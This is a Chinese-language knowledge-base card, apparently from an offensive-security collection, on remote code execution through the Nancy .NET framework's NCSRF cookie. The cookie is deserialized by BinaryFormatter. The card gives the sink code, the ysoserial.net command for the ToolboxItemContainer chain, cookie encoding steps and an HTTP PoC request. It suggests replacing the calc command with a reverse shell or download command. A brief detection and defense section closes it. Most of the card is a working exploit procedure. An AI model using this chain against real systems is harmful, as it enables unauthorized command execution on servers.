---
id: web-dotnet-deser-nancy-ncsrf-cookie-binaryformatter
title: Nancy 框架 NCSRF Cookie 反序列化：Base64 BinaryFormatter 流直入 Nancy.DefaultObjectSerializer.Deserialize，ysoserial ToolboxItemContainer 链 RCE
type: scenario
domain: web
path: web/dotnet/deserialization
technique: nancy-ncsrf-cookie-binaryformatter-deserialization
tags:
- dotnet
- nancy
- binaryformatter
- deserialization
- cookie
- csrf-token
- ysoserial
- toolboxitemcontainer
- rce
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V909
  verified_at: '2026-11-17T15:32:47+08:00'
  notes: 已对照 9093 原文与 img01-07 核对：img02 首次请求 Set-Cookie NCSRF（Nancy.Demo.Samples/localhost:18603）；img03 Base64 解码为 Nancy, Version=0.16.1.0 的 Nancy.Security.CsrfToken 及 <RandomBytes>/<CreatedDate>/<Hmac> 字段；img04 替换 NCSRF 为 ysoserial ToolboxItemContainer payload 后响应 500 且计算器弹出；img05 Nancy.DefaultObjectSerializer.Deserialize 源码（Convert.FromBase64String→new BinaryFormatter().Deserialize(MemoryStream)）与卡内一致；img06 ysoserial ToolboxItemContainer/ToolboxItemSerializer 两包装类；img07 ToolboxItemSerializer 反序列化构造函数取 Stream 字节再 BinaryFormatter 反序列化，与卡内 ToolboxItemContainer 链描述一致；原文自写 payload 的 AssemblyName+Stream 结构亦一致。Cookie 中 Nancy 0.16.1.0 仅为 Demo 程序集示例版本，原文未给受影响版本区间，affected_versions 未设正确。dedup：KB 无既有 Nancy/NCSRF 卡，与 toolboxitemcontainer 容器卡（本卡的内层链）及 TFRP 卡为关联不同链；dup-scan 无涉及 pair。未验证点：未实际复现（依赖 Windows/.NET Framework 环境）。
url: /docs/web/dotnet/deserialization/web-dotnet-deser-nancy-ncsrf-cookie-binaryformatter/
draft: false
kb_aliases:
- Nancy 反序列化
- NCSRF cookie 反序列化
- Nancy.DefaultObjectSerializer
- Nancy.Security.CsrfToken
- Nancy cookie RCE
---

## 一句话结论

Nancy 轻量级 Web 框架用 BinaryFormatter 序列化 CSRF token 并写进 `NCSRF` Cookie：`Nancy.DefaultObjectSerializer.Deserialize()` 对 Cookie 值先 `Convert.FromBase64String` 再 `new BinaryFormatter().Deserialize(stream)`，没有任何类型限制。攻击者把 Cookie 换成 ysoserial.net 生成的 BinaryFormatter payload（如 `ToolboxItemContainer` 链，内层 TextFormattingRunProperties），URL 编码后作为 `NCSRF` 值发送，即可在服务端执行任意命令（原文复现弹出计算器）。

## 原理

- **正常业务中的 NCSRF Cookie**：Nancy 示例应用首次请求响应带 `Set-Cookie: NCSRF=<base64>`；Base64 解码后是 BinaryFormatter 流，内容为 `Nancy.Security.CsrfToken`（字段 `<RandomBytes>k__BackingField`、`<CreatedDate>k__BackingField`、`<Hmac>k__BackingField`），程序集为 `Nancy, Version=0.16.1.0`。
- **危险 sink**：`Nancy.DefaultObjectSerializer.Deserialize(string sourceString)` 的实现为：
  ```csharp
  byte[] buffer = Convert.FromBase64String(sourceString);
  BinaryFormatter binaryFormatter = new BinaryFormatter();
  using (MemoryStream memoryStream = new MemoryStream(buffer, false))
      result = binaryFormatter.Deserialize(memoryStream);
  ```
  即 Cookie 内容被直接当作 BinaryFormatter 流反序列化，攻击者完全控制流内容，等价于任意 BinaryFormatter 反序列化入口。
- **利用链**：用 ysoserial.net `-f binaryformatter -g ToolboxItemContainer` 生成 payload。该链外层是 GAC 中合法的 `System.Drawing.Design.ToolboxItemContainer+ToolboxItemSerializer`，其反序列化构造函数把 `Stream` 字段字节再次交给 BinaryFormatter；内层用 `TextFormattingRunProperties` 经 XamlReader/ObjectDataProvider 执行命令。外层类型合法、内层 gadget 嵌套，是 BinaryFormatter 入口的通用打法。
- **投递方式**：payload 是二进制序列化流，需先 Base64、再对整个 Cookie 值做 URL 编码，放进请求头 `Cookie: NCSRF=...`；Nancy 解析 Cookie 后走默认序列化器完成反序列化（原文请求返回 500，同时计算器弹出，说明执行发生在反序列化阶段）。
- **为什么能过**：Nancy 默认序列化器未使用类型白名单/Binder，Cookie 又是客户端完全可控的输入；只要目标进程具备内层 gadget 依赖（System.Drawing.Design、Microsoft.PowerShell.Editor 等），即可打通。

## 触发条件

- 目标为使用 Nancy 框架（默认 `DefaultObjectSerializer`）且启用了 CSRF token/Cookie 机制的 .NET Web 应用；
- 应用会在请求处理中反序列化 `NCSRF` Cookie（默认行为），且未替换为安全序列化器；
- 目标 .NET Framework 加载内层 gadget 依赖：ToolboxItemContainer 链需 `System.Drawing.Design`（GAC 自带）+ TFRP 需 `Microsoft.PowerShell.Editor.dll`（或改 TypeConfuseDelegate 需 .NET 4.5+）；
- 攻击者能向应用发送任意 Cookie，无需登录（CSRF token 校验发生在反序列化之后）。

## 利用步骤

1. 访问目标任意页面，观察 `Set-Cookie: NCSRF=<base64>`；对值做 URL decode + Base64 decode，确认是 BinaryFormatter 流且含 `Nancy.Security.CsrfToken`，判定 Nancy 默认序列化器在使用。
2. 用 ysoserial.net 生成 BinaryFormatter 载荷：
   ```powershell
   .\ysoserial.exe -f binaryformatter -g ToolboxItemContainer -c "calc"
   ```
   得到 Base64 字符串（输出可直接作为 payload 的 Base64 部分）。
3. 对 Base64 结果再做 URL 编码（`+`→`%2B`、`/`→`%2F`、`=`→`%3D`），构造请求头：`Cookie: NCSRF=<urlencoded base64>`。
4. 发送请求（原文用 Burp Repeater 修改 Cookie），服务端返回 500，同时命令执行（计算器弹出）；将 `-c` 换成反弹 shell/下载命令即可进一步利用。
5. 若 TFRP 依赖缺失导致失败，改用 `TypeConfuseDelegate`（`-g TypeConfuseDelegate`）或目标环境可用的其他 BinaryFormatter gadget。

## PoC

```powershell
# 生成 payload（ysoserial.net）
ysoserial.exe -f binaryformatter -g ToolboxItemContainer -c calc
```

```http
GET / HTTP/1.1
Host: target:18603
Cookie: NCSRF=AAEAAAD%2f%2f%2f%2f%2fAQAAAAAAAAAMAgAAAFhTeXN0ZW0u...（ysoserial 输出 URL 编码后）
```

响应 500，命令 `calc` 在服务器端执行（原文截图验证）。

## 变体与关联

- 变体：内层 gadget 换 TypeConfuseDelegate（.NET 4.5+）或任意 BinaryFormatter gadget；外层也可直接用 ysoserial 的其他 BinaryFormatter 链（如 TextFormattingRunProperties 直接作为顶层类型，若目标加载 PowerShell Editor）。
- 关联：[[web-dotnet-deser-toolboxitemcontainer-stream-field-binaryformatter]]——本卡使用的二段反序列化容器链的机制与自定义 PoC 代码。
- 关联：[[web-dotnet-deser-textformattingrunproperties-xamlreader-odp-gadget]]——内层 XAML/ObjectDataProvider 执行链。
- 关联：[[web-dotnet-deser-typeconfusedelegate-sortedset-delegate-confusion]]——TFRP 不可用时的替代内层链。
- 边界：应用替换默认序列化器/禁用 CSRF Cookie、或目标缺少 gadget 依赖时失效；Cookie 长度限制可能截断大 payload。

## 检测与防御

- 检测：`NCSRF`（及其他 Nancy Cookie）值 Base64 解码后出现 `AAEAAAD`（BinaryFormatter 流魔数）、`System.Drawing.Design`、`ToolboxItemContainer`、`TextFormattingRunProperties`、`SortedSet` 等类型名；单个 Cookie 长度异常；反序列化阶段出现 500 后进程创建 cmd/powershell。
- 防御：升级/配置 Nancy 使用安全序列化器（避免 BinaryFormatter）；禁用或替换默认 Cookie 序列化；在代码层对反序列化类型做白名单（SerializationBinder）；.NET Framework 侧通过注册表/代码禁用 BinaryFormatter；WAF 对 Cookie 中的 BinaryFormatter 特征做拦截。
